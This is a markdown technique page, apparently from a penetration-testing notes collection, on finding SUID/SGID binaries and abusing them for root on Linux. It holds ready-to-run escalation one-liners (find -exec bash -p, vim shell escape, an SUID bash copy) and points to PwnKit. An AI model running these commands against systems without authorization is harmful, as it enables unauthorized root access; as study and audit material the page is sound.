---
title: SUID Binary Abuse (Linux privesc)
slug: suid-binary-abuse
category: techniques
updated: "2026-11-02"
summary: "Enumerate SUID/SGID binaries and abuse via GTFOBins for root shell; catches both system binaries with known GTFOBins entries and custom SUID scripts/binaries"
tags: [linux, privesc, suid, sgid, gtfobins]
sensitive: false
---

# SUID Binary Abuse

## When to use
Any low-priv Linux shell — run this enumeration early, before kernel exploits or heavier
privesc paths. Precondition: none beyond basic shell access; `find` works without privilege.

## Key facts / commands
```bash
find / -perm -4000 -type f 2>/dev/null          # SUID
find / -perm -2000 -type f 2>/dev/null          # SGID
find / -perm -4000 -ls 2>/dev/null              # same, with owner/size for triage

# Cross-reference every non-standard hit against GTFOBins before anything custom:
# https://gtfobins.github.io/#+suid

# Common abused system binaries (check GTFOBins for the current flag syntax)
find . -exec /bin/bash -p \; -quit              # find with SUID bit
/usr/bin/vim -c ':!/bin/sh'                      # vim with SUID
cp /bin/bash /tmp/b && chmod +s /tmp/b && /tmp/b -p   # using an SUID copy primitive (cp/python/etc.)

# pkexec — CVE-2021-4034 (PwnKit), check version first
```

## Gotchas
- A SUID binary with no GTFOBins entry is likely a **custom** script/binary — read it (strings,
  ltrace, or source if available) rather than assuming it's a dead end; custom SUID wrappers
  are audited the same way as a sudo wrapper (see the symlink-chain pattern in
  `privilege-escalation`).
- `-p` flag matters for `bash`/`sh` spawned from an SUID binary — without it bash drops the
  euid immediately (`-p` preserves privileges in non-interactive-safe mode).
- SGID (`-perm -2000`) escalates to a **group**, not root directly — still useful if that group
  (e.g. `shadow`, `docker`) gives a further path.
- Don't confuse a SUID binary owned by a non-root user (e.g. SUID-to-another-unprivileged-user)
  with a root privesc — check the owner, not just the bit.

## References
- Relacionado: `privilege-escalation`, `cron-job-hijack`, `copy-fail-cve-2026-31431-af-alg-page-cache`
